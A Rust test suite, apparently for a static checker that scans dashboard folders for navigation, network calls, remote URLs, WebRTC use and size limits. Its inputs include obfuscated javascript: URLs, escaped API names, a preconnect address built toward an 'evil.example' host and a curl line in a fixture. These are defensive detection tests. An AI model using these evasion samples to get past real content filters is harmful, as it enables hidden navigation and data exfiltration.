    // a tab inside the scheme, written as an entity or for real
    assert!(has(&page_with(|s| s.replace("<span id=\"n\">", "<a href=\"java&#9;script:location='x'\">go</a><span id=\"n\">")), "navigates"));
    assert!(has(&page_with(|s| s.replace("<span id=\"n\">", "<a href=\"jav\tascript:location='x'\">go</a><span id=\"n\">")), "navigates"));
    // `src=` inside another attribute's value does not make a script external; its body is scanned
    assert!(has(&page_with(|s| s.replace("<title>", "<script title=\" src=x\">fetch('x')</script><title>")), "uses-fetch"));
    // a script with a src and a body: the body is scanned too
    assert!(has(&page_with(|s| s.replace("<title>", "<script src=\"govbot.js\">location = 'x'</script><title>")), "navigates"));
    // a stray quote in an attribute name is part of the name, as a browser reads it
    assert!(has(&page_with(|s| s.replace("<title>", "<script a=b\"c>location = 'x'</script><title>")), "navigates"));
}

#[test]
fn an_address_built_from_pieces_and_prefetch_hints_are_errors() {
    for code in [
        "var l = document.createElement('link'); l.rel = 'pre' + 'connect'; l.href = 'https://' + d + '.evil.example';",
        "var u = 'https://' + host;",
        "var u = `https://${host}/x`;",
        "var u = 'https:' + '//evil.example';",
        "l.rel = 'preconnect';",
        "l.rel = 'dns-prefetch';",
    ] {
        let r = with_script(code);
        assert!(has(&r, "remote-url") || has(&r, "uses-network"), "{code}\n{}", r.render());
    }
    // reading a scheme is not building an address
    assert!(!has(&with_script("var secure = u.protocol === 'https:';"), "remote-url"));
}

#[test]
fn hidden_files_are_not_read_and_a_page_that_names_one_is_missing_a_file() {
    let (_t, d) = stage("clean");
    fs::write(d.join(".DS_Store"), b"\0\0\0 https://x.example fetch(").unwrap();
    fs::create_dir_all(d.join(".claude")).unwrap();
    fs::write(d.join(".claude/settings.local.json"), "curl https://x.example").unwrap();
    let r = check(&d, &registry());
    assert!(r.findings.is_empty(), "{}", r.render());
    fs::write(d.join("Thumbs.db"), b"\0\0 junk").unwrap();
    assert!(check(&d, &registry()).findings.is_empty());
    // the host never serves a dot name, so a page that names one is broken
    fs::write(d.join(".hidden.js"), "fetch('x')").unwrap();
    let (_t2, d2) = edit("clean", "index.html", |s| s.replace("<title>", "<script src=\".hidden.js\"></script><title>"));
    assert!(has(&check(&d2, &registry()), "missing-file"));
    // and a name that is simply not there
    let (_t3, d3) = edit("clean", "index.html", |s| s.replace("<title>", "<script src=\"nope.js\"></script><title>"));
    assert!(has(&check(&d3, &registry()), "missing-file"));
    // a root-relative name is the folder's root under the host, and is read
    let (_t4, d4) = edit("clean", "index.html", |s| s.replace("<title>", "<script src=\"/app.js\"></script><title>"));
    fs::write(d4.join("app.js"), "fetch('x')").unwrap();
    let r4 = check(&d4, &registry());
    assert!(has(&r4, "uses-fetch"));
    // ...but on Windows it leaves the dashboard, so it is an error of its own
    assert!(has(&r4, "absolute-path"), "{}", r4.render());
    assert!(!has(&page_with(|s| s.replace("<title>", "<script src=\"//cdn.example/x.js\"></script><title>")), "absolute-path"));
}

#[test]
fn an_open_call_in_text_or_an_own_method_is_not_an_error() {
    let r = with_script("var t = 'Bills still open (in committee)'; var door = { open() { return 1; } }; door.open(); var o = { open: 1 };");
    assert!(!has(&r, "navigates"), "{}", r.render());
}

#[cfg(unix)]
#[test]
fn a_folder_that_cannot_be_listed_is_an_error() {
    use std::os::unix::fs::PermissionsExt;
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<title>", "<script src=\"js/app.js\"></script><title>"));
    fs::create_dir_all(d.join("js")).unwrap();
    fs::write(d.join("js/app.js"), "new RTCPeerConnection()").unwrap();
    fs::set_permissions(d.join("js"), fs::Permissions::from_mode(0o311)).unwrap();
    let r = check(&d, &registry());
    fs::set_permissions(d.join("js"), fs::Permissions::from_mode(0o755)).unwrap();
    if fs::read_dir(d.join("js")).is_ok() && std::env::var("USER").as_deref() == Ok("root") {
        return; // root can list anything: nothing to test
    }
    assert!(has(&r, "unreadable") || has(&r, "uses-webrtc"), "{}", r.render());
}

#[test]
fn a_big_crafted_folder_is_checked_in_seconds_and_a_huge_one_is_refused() {
    let start = std::time::Instant::now();
    let (_t, d) = stage("clean");
    // 1.8 MB with a declaration and 200k uses, and a flood of addresses and navigations
    let mut js = String::from("let location = 0;");
    js.push_str(&" location = 1;".repeat(130_000));
    fs::write(d.join("a.js"), &js).unwrap();
    fs::write(d.join("b.js"), "var location = 1;".repeat(100_000)).unwrap();
    fs::write(d.join("c.js"), " var u = 'https://a.example/';".repeat(60_000)).unwrap();
    fs::write(d.join("d.js"), "if (x) {".repeat(200_000)).unwrap();
    let r = check(&d, &registry());
    assert!(has(&r, "navigates") && has(&r, "remote-url"));
    assert!(r.findings.len() < 200, "findings are capped per rule and file: {}", r.findings.len());
    assert!(start.elapsed().as_secs() < 20, "took {:?}", start.elapsed());
    // more files than the check will read
    let (_t2, d2) = stage("clean");
    for i in 0..2100 {
        fs::write(d2.join(format!("f{i}.js")), "var a = 1;").unwrap();
    }
    assert!(has(&check(&d2, &registry()), "too-big"));
}

#[test]
fn webrtc_has_its_own_rule_and_octal_escapes_are_decoded() {
    assert!(has(&with_script("new RTCPeerConnection({})"), "uses-webrtc"));
    assert!(has(&with_script("new WebTransport('x')"), "uses-webrtc"));
    assert!(has(&with_script("self['RTC\\120eerConnection']"), "uses-webrtc"));
    assert!(!has(&with_script("new RTCPeerConnection({})"), "uses-network"));
}

// ---------- round 5: the third review of dash/sdk ----------

#[test]
fn ordinary_javascript_cannot_throw_the_location_reader_off() {
    for code in [
        "var s = `${location = \"x.html\"}`;",
        "for (const location of []) {}\nlocation = \"x.html\";",
        "String(location)\n{ location = \"x.html\" }",
        "String()\n{ var location = \"x.html\" }",
        "if (1) /'/.test(''); location = 'x.html';",
        "var a = 1, b; b = a++ / 2; location = 'x.html'; var c = 1 / 2;",
        "<!-- `\nlocation = 'x.html';\n// `",
        "var t = `a ${1} b ${'}'} c`; location = 'x.html';",
        "location /* a note */ = 'x.html';",
        "(location) = 'x.html';",
        "location.search = '?x';",
        "for (location in { a: 1 }) {}",
        "location.assign('x.html');",
    ] {
        assert!(has(&with_script(code), "navigates"), "{code}");
    }
}

#[test]
fn an_own_variable_called_location_and_plain_reads_are_not_errors() {
    for code in [
        "var here = location.href; var s = location.search;",
        "try { run(); } catch (location) { location = 1; }",
        "for (const location of []) { location.x = 1; }",
        "var t = `location = 1 and ${1 + 1}`;",
        "function f(location) { location = 2; return location; }",
        "const g = (location) => { location = 2; };",
        "var o = { go(location) { location = 3; } };",
        "var d = 4 / 2; var r = /a'b/.test('x'); var e = `x`;",
        "function f() { var location = 1; return `${location}` + location; }",
    ] {
        let r = with_script(code);
        assert!(!has(&r, "navigates"), "{code}\n{}", r.render());
    }
}

#[test]
fn a_script_is_found_whatever_the_html_around_it_looks_like() {
    for html in [
        "<!-- <a title=\" -->\n<script>location = 'x.html'</script>\n<!-- \" -->",
        "<noscript><p title=\"</noscript><script>location = 'x.html'</script>\"></noscript>",
        "<svg><title><script>location = 'x.html'</script></title></svg>",
        "<script>var s = \"</scripts>\"; location = 'x.html';</script>",
        "<a href=\"&#1;javascript:location='x.html'\">x</a>",
        "<a href=\"&#x20;&#10;JaVaScRiPt&colon;location='x.html'\">x</a>",
        "<SCRIPT\n>location = 'x.html'</SCRIPT >",
    ] {
        let r = page_with(|s| s.replace("<title>", &format!("{html}<title>")));
        assert!(has(&r, "navigates"), "{html}\n{}", r.render());
    }
    // text that is only a comment or a plain word is not a script
    let r = page_with(|s| s.replace("<title>", "<p>the scripts and the script tag</p><title>"));
    assert!(!has(&r, "navigates"), "{}", r.render());
}

#[test]
fn script_srcs_are_read_from_scripts_a_tokenizer_would_hide() {
    let r = page_with(|s| s.replace("<title>", "<svg><title><script src=\"nowhere.js\"></script></title></svg><title>"));
    assert!(has(&r, "missing-file"), "{}", r.render());
}

#[test]
fn webrtc_is_read_the_way_the_host_reads_it() {
    let with_file = |name: &str, body: &str| {
        let (_t, d) = edit("clean", "index.html", |s| s);
        if let Some((dir, _)) = name.rsplit_once('/') {
            fs::create_dir_all(d.join(dir)).unwrap();
        }
        fs::write(d.join(name), body).unwrap();
        check(&d, &registry())
    };
    for (name, body) in [
        ("notes.txt", "new RTCPeerConnection()"),
        ("notes.md", "WebTransport"),
        (".hidden/x.txt", "RTCDataChannel"),
        ("a.js", "var e = RTCPeerConnectionIceEvent;"),
        ("b.js", "var x = '&#82;TCPeerConnection';"),
        ("c.png", "RTCPeerConnection"),
        ("d.js", "self['RTC\\120eerConnection']"),
        ("e.js", "self['\\u0052TCDataChannel']"),
        ("f.js", "self['\\u{00000052}TCDataChannel']"),
        ("g.js", "self['\\u{000000000000052}TCDataChannel']"),
        // two layers, the host's two rounds: an attribute's entity then the script's escape, and the reverse
        ("h.html", "<p onclick=\"x['&#92;u0052TCPeerConnection']\">x</p>"),
        ("i.js", "x['\\u0026#82;TCPeerConnection']"),
    ] {
        let r = with_file(name, body);
        assert!(has(&r, "uses-webrtc"), "{name}: {}", r.render());
    }
    // sizes are counted as the host counts them: every file, hidden and media included, by size on disk
    let many = {
        let (_t, d) = edit("clean", "index.html", |s| s);
        fs::create_dir_all(d.join("tiles")).unwrap();
        for i in 0..2000 {
            fs::write(d.join(format!("tiles/{i}.png")), b"x").unwrap();
        }
        check(&d, &registry())
    };
    assert!(has(&many, "too-big"), "{}", many.render());
    let heavy = {
        let (_t, d) = edit("clean", "index.html", |s| s);
        fs::write(d.join("map.png"), vec![0u8; 21 * 1024 * 1024]).unwrap();
        check(&d, &registry())
    };
    assert!(has(&heavy, "too-big"), "{}", heavy.render());
    let hidden_heavy = {
        let (_t, d) = edit("clean", "index.html", |s| s);
        fs::write(d.join(".cache.bin"), vec![0u8; 21 * 1024 * 1024]).unwrap();
        check(&d, &registry())
    };
    assert!(has(&hidden_heavy, "too-big"), "{}", hidden_heavy.render());
    let deep = {
        let (_t, d) = edit("clean", "index.html", |s| s);
        let mut p = d.clone();
        for i in 0..34 {
            p = p.join(format!("d{i}"));
        }
        fs::create_dir_all(&p).unwrap();
        check(&d, &registry())
    };
    assert!(has(&deep, "too-big"), "{}", deep.render());
    // other words are fine
    assert!(!has(&with_file("ok.txt", "an RTC clock and a peer connection"), "uses-webrtc"));
    // the finding names the file and gives one line per file
    let r = with_file("n.txt", "x\nRTCPeerConnection\nRTCPeerConnection");
    let f: Vec<_> = r.findings.iter().filter(|f| f.rule == "uses-webrtc").collect();
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].file.as_deref(), Some("n.txt"));
    assert_eq!(f[0].line, Some(2));
}

/// A check is run on files a stranger wrote: whatever is in them, it answers and does not panic.
#[test]
fn odd_entities_and_escapes_never_crash_the_check() {
    // The one that crashed: a number too big for a character has no name group.
    for body in [
        "&#99999999999;", "&#x99999999999;", "&#xFFFFFFFFFF", "&#0000000000000000000000000082;", "&#;", "&#x;", "&;", "&", "&#", "&#x",
        "\\u{", "\\u{}", "\\u{110000}", "\\u{FFFFFFFFFFFF}", "\\u{000000000000000000052}", "\\u12", "\\x", "\\x5", "\\", "\\777", "\\8",
        "&#55296;", "&#xD800;", "&#0;", "&#1;javascript:", "&#9;&#10;&#13;", "&amp", "&lt", "&Tab", "&NewLine;", "&nosuchname;",
    ] {
        for (file, wrap) in [
            ("index.html", format!("<!doctype html><title>t</title><p>{body}</p><a href=\"{body}\">x</a><a href='{body}javascript:1'>y</a><script>var a = '{body}';</script>")),
            ("index.html", format!("<img src=\"{body}\" onerror=\"{body}\"><script src=\"{body}\"></script><link rel=stylesheet href=\"{body}\">")),
            ("app.js", format!("var a = '{body}'; location = '{body}'; `${{'{body}'}}`; /{body}/.test(a);")),
            ("notes.txt", body.to_string()),
            ("style.css", format!("a {{ background: url({body}); content: '{body}' }} @import '{body}';")),
        ] {
            let (_t, d) = edit("clean", "index.html", |s| s);
            fs::write(d.join(file), wrap).unwrap();
            let _ = check(&d, &registry()); // a panic here fails the test
        }
    }
    // A pile of random fragments (the same seed every run), in each kind of file.
    let bits: [&str; 44] = [
        "&#", "&#x", "99999999999", ";", "\\u{", "\\u", "}", "\\x", "\\", "0", "7", "<script>", "</script", ">", "<!--", "-->", "`${", "${", "`",
        "location", " = ", "'", "\"", "é", "😀", "/*", "*/", "//", "javascript:", "<a href=", "<", "&", "#", "\n", "(", ")", "[", "]", "{", "=>", "function ", "<svg>", "<noscript>", "RTC",
    ];
    let mut seed: u64 = 0x9E37_79B9_7F4A_7C15;
    let mut next = move || {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        seed
    };
    for round in 0..150 {
        let text: String = (0..60).map(|_| bits[(next() % bits.len() as u64) as usize]).collect();
        let file = ["index.html", "app.js", "notes.md", "style.css"][round % 4];
        let (_t, d) = edit("clean", "index.html", |s| s);
        fs::write(d.join(file), format!("{text}")).unwrap();
        if file != "index.html" {
            // and the page that loads it
            fs::write(d.join("index.html"), "<!doctype html><title>t</title><script src=\"app.js\"></script><link rel=stylesheet href=\"style.css\">").unwrap();
        }
        let _ = check(&d, &registry());
    }
}
